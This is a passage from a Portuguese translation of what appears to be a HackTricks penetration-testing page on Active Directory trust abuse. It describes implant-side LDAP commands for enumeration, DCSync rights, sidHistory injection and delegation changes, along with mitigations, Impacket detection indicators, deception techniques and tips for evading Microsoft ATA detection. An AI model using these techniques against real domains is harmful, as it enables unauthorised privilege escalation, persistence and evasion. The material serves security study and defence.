Além disso, se a **vítima tiver montado o disco rígido**, o invasor poderia armazenar **backdoors** na **pasta de inicialização do disco rígido** por meio do processo da **sessão RDP** . Essa técnica é chamada de **RDPInception.**


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>Mitigação do abuso de confiança entre domínios

### <span class="translation-source-anchor" id="sid-filtering"></span>**Filtragem de SID:**

- O risco de ataques que exploram o atributo de histórico de SID entre relações de confiança entre florestas é mitigado pela filtragem de SID, ativada por padrão em todas as relações de confiança entre florestas. Isso se baseia na suposição de que as relações de confiança dentro de uma floresta são seguras, considerando a floresta, e não o domínio, como limite de segurança, conforme a posição da Microsoft.
- No entanto, há um porém: a filtragem de SID pode interromper aplicativos e o acesso dos usuários, levando à sua desativação ocasional.

### <span class="translation-source-anchor" id="selective-authentication"></span>**Autenticação seletiva:**

- Nas relações de confiança entre florestas, o uso da autenticação seletiva garante que os usuários das duas florestas não sejam autenticados automaticamente. Em vez disso, são necessárias permissões explícitas para que os usuários acessem domínios e servidores dentro do domínio ou da floresta confiável.
- É importante observar que essas medidas não protegem contra a exploração do Contexto de Nomenclatura de Configuração (NC) gravável nem contra ataques à conta de confiança.

[**Mais informações sobre relações de confiança entre domínios em ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>Abuso de AD baseado em LDAP a partir de implantes no host

A [coleção LDAP BOF](https://github.com/P0142/LDAP-Bof-Collection) reimplementa primitivas LDAP no estilo bloodyAD como arquivos Beacon Object (BOF) x64 que são executados inteiramente dentro de um implante no host (por exemplo, Adaptix C2). Os operadores compilam o pacote com `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make`, carregam `ldap.axs` e, em seguida, chamam `ldap <subcommand>` a partir do beacon. Todo o tráfego usa o contexto de segurança de logon atual via LDAP (389) com assinatura/selagem ou LDAPS (636) com confiança automática em certificados, portanto não são necessários proxies SOCKS nem artefatos em disco.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>Enumeração LDAP no lado do implante

- `get-users`, `get-computers`, `get-groups`, `get-usergroups` e `get-groupmembers` resolvem nomes curtos/caminhos de UO em DNs completos e extraem os objetos correspondentes.
- `get-object`, `get-attribute` e `get-domaininfo` obtêm atributos arbitrários (incluindo descritores de segurança), além dos metadados da floresta/domínio de `rootDSE`.
- `get-uac`, `get-spn`, `get-delegation` e `get-rbcd` expõem candidatos a roasting, configurações de delegação e descritores existentes de [Delegação Restrita Baseada em Recursos](resource-based-constrained-delegation.md) diretamente do LDAP.
- `get-acl` e `get-writable --detailed` analisam a DACL para listar os trustees, as permissões (GenericAll/WriteDACL/WriteOwner/gravações de atributos) e a herança, fornecendo alvos imediatos para escalonamento de privilégios via ACL.

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>Primitivas de gravação LDAP para escalonamento e persistência

- Os BOFs de criação de objetos (`add-user`, `add-computer`, `add-group`, `add-ou`) permitem ao operador preparar novos principais ou contas de máquina onde houver permissões na UO. `add-groupmember`, `set-password`, `add-attribute` e `set-attribute` sequestram diretamente os alvos assim que são encontradas permissões de gravação de propriedades.
- Comandos focados em ACL, como `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite` e `add-dcsync`, convertem WriteDACL/WriteOwner em qualquer objeto do AD em redefinições de senha, controle de associação a grupos, ou privilégios de replicação DCSync, sem deixar artefatos do PowerShell/ADSI. Os equivalentes `remove-*` removem as ACEs injetadas.

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>Delegação, Kerberoasting e abuso de Kerberos

- `add-spn`/`set-spn` tornam imediatamente um usuário comprometido vulnerável a Kerberoasting; `add-asreproastable` (alternância de UAC) o marca para AS-REP roasting sem tocar na senha.
- Macros de delegação (`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`) reescrevem `msDS-AllowedToDelegateTo`, sinalizadores UAC ou `msDS-AllowedToActOnBehalfOfOtherIdentity` a partir do beacon, habilitando caminhos de ataque com delegação restrita/irrestrita/RBCD e eliminando a necessidade de PowerShell remoto ou RSAT.

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>Injeção de sidHistory, realocação de UO e configuração da superfície de ataque

- `add-sidhistory` injeta SIDs privilegiados no histórico de SID de uma entidade controlada (consulte [Injeção de SID-History](sid-history-injection.md)), proporcionando herança de acesso discreta inteiramente por LDAP/LDAPS.
- `move-object` altera o DN/UO de computadores ou usuários, permitindo que um invasor coloque ativos sob direitos delegados antes de usar `set-password`, `add-groupmember` ou `add-spn`. Consulte [Realocação de UO e direitos herdados](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions) para ver as permissões de movimentação e as verificações de herança.
- Comandos de remoção estritamente delimitados (`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember` etc.) permitem uma reversão rápida depois que o operador coleta credenciais ou estabelece persistência, minimizando a telemetria.

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure e Azure -> AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>Algumas defesas gerais

[**Saiba mais aqui sobre como proteger credenciais.**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**Medidas defensivas para proteção de credenciais**

- **Restrições para administradores de domínio**: recomenda-se que administradores de domínio só possam fazer login em controladores de domínio, evitando seu uso em outros hosts.
- **Privilégios de contas de serviço**: os serviços não devem ser executados com privilégios de administrador de domínio (DA), para manter a segurança.
- **Limitação temporal de privilégios**: a duração das tarefas que exigem privilégios de DA deve ser limitada. Isso pode ser feito da seguinte forma: `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **Mitigação de retransmissão LDAP**: audite os IDs de evento 2889/3074/3075 e, em seguida, imponha a assinatura LDAP e a vinculação de canal LDAPS em controladores de domínio e clientes para bloquear tentativas de ataque MITM/retransmissão LDAP.

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Identificação por impressão digital em nível de protocolo das atividades do Impacket

Se quiser detectar técnicas comuns de ataque a AD, **não confie apenas em artefatos controlados pelo operador** , como binários renomeados, nomes de serviços, arquivos batch temporários ou caminhos de saída. Estabeleça uma linha de base de como clientes Windows legítimos geram tráfego [Kerberos](kerberos-authentication.md), [NTLM](../ntlm/README.md), SMB, LDAP, DCE/RPC e WMI e, em seguida, procure **peculiaridades de implementação** que persistem mesmo depois que o operador edita `psexec.py`, `wmiexec.py`, `dcomexec.py`, `atexec.py` ou `ntlmrelayx.py`.<sup>[[8]](#references)</sup>

- **Possíveis indicadores independentes de alta confiança** (após validação em relação à sua própria linha de base):
  - DCE/RPC autenticado usando `auth_context_id = 79231 + ctx_id`
  - Preenchimento do padding de autenticação DCE/RPC com `0xff`
  - Vinculações LDAP Kerberos que colocam um `AP-REQ` Kerberos bruto diretamente em `mechToken` do SPNEGO
  - Solicitações de negociação SMB2/3 com valores de `ClientGuid` que parecem ASCII
  - `IWbemLevel1Login::NTLMLogin` do WMI usando o namespace não padrão `//./root/cimv2`
  - Valores de nonce Kerberos codificados diretamente
- **Mais adequados como recursos de correlação/classificação**:
  - Listas esparsas ou duplicadas de tipos de criptografia Kerberos, `PA-DATA` incomum/ausente ou ordenação de tipos de criptografia em TGS-REQ diferente da nativa do Windows
  - Mensagens NTLM Tipo 1 sem informações de versão ou mensagens Tipo 3 com nomes de host nulos
  - NTLMSSP bruto transportado em DCE/RPC em vez de SPNEGO, trailers de verificação DCE/RPC ausentes ou incompatibilidades de OID entre SPNEGO e Kerberos
  - Vários desses traços do mesmo host/usuário/sessão/período são muito mais fortes do que qualquer campo fraco isolado
- **Use como enriquecimento, não como alertas independentes**:
  - Nomes de arquivo padrão, caminhos de saída, nomes de serviço aleatórios, nomes de arquivo de lote temporários, nomes de conta de computador padrão e strings específicas de ferramentas para HTTP/WebDAV/RDP/MSSQL
  - São fáceis de alterar pelos operadores e é melhor usá-los para explicar por que um agrupamento entre protocolos é suspeito
- **Observações operacionais**:
  - Alguns desses sinais exigem tráfego descriptografado, análise de [PCAP/Zeek](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW ou visibilidade do lado do serviço
  - Valide com clientes Samba/Linux, dispositivos e software legado antes de promover os sinais a alertas
  - Promova as detecções de enriquecimento -> investigação -> alerta à medida que ganha confiança na linha de base

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**Implementação de técnicas de dissimulação**

- Implementar dissimulação envolve preparar armadilhas, como usuários ou computadores chamariz, com características como senhas que não expiram ou marcadas como Trusted for Delegation. Uma abordagem detalhada inclui criar usuários com direitos específicos ou adicioná-los a grupos com privilégios elevados.<sup>[[2]](#references)</sup>
- Um exemplo prático envolve usar ferramentas como: `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- Mais informações sobre a implantação de técnicas de dissimulação podem ser encontradas em [Deploy-Deception no GitHub](https://github.com/samratashok/Deploy-Deception).

### <span class="translation-source-anchor" id="identifying-deception"></span>**Identificação de dissimulação**

- **Para objetos de usuário**: indicadores suspeitos incluem ObjectSID atípico, logons pouco frequentes, datas de criação e uma baixa contagem de senhas incorretas.
- **Indicadores gerais**: comparar os atributos de possíveis objetos chamariz com os de objetos genuínos pode revelar inconsistências. Ferramentas como [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster) podem ajudar a identificar essas dissimulações.

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**Como contornar sistemas de detecção**

- **Como contornar a deteção do Microsoft ATA**:
  - **Enumeração de usuários**: Evite enumerar sessões em controladores de domínio para impedir a deteção pelo ATA.
  - **Falsificação de tíquetes**: Utilizar chaves **aes** para criar tíquetes ajuda a escapar da deteção, evitando o downgrade para NTLM.
  - **Ataques DCSync**: Recomenda-se executar a partir de um dispositivo que não seja um controlador de domínio para evitar a deteção pelo ATA, pois a execução diretamente de um controlador de domínio gerará alertas.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Um guia para atacar relações de confiança entre domínios](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Forjando relações de confiança para enganar no Active Directory](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [De administrador de domínio a administrador corporativo](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [Coleção LDAP BOF – Kit de ferramentas LDAP em memória para exploração do Active Directory](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! Transformando hashes NTLM em uma lista de palavras](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [CTF Barbhack 2025 (laboratório NetExec AD) – Piratas](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – Analisando o Impacket](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon: assumindo o controle de contas do Active Directory via Netlogon](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - Como gerenciar as alterações nas conexões de canal seguro do Netlogon associadas à CVE-2020-1472](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [Uma jornada pelas interfaces esquecidas de sessão nula e MS-RPC](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [Filtro SID como limite de segurança entre domínios? (Parte 4) - Pesquisa sobre como contornar a filtragem de SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [Filtro SID como limite de segurança entre domínios? (Parte 5) - Ataque de confiança Golden GMSA - do domínio filho ao domínio pai](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [Filtro SID como limite de segurança entre domínios? (Parte 6) - Ataque de confiança por alteração de esquema - do domínio filho ao domínio pai](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [De DA a EA com ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [Escalando de administradores de domínio filho a administradores corporativos em 5 minutos, explorando o AD CS: continuação](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [Um ACE na manga: projetando backdoors de DACL do Active Directory](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [Código-fonte do módulo pre2k do NetExec](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Microsoft ADSchema - atributo msDS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - HTB Pirata](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
{{#include ../../banners/hacktricks-training.md}}
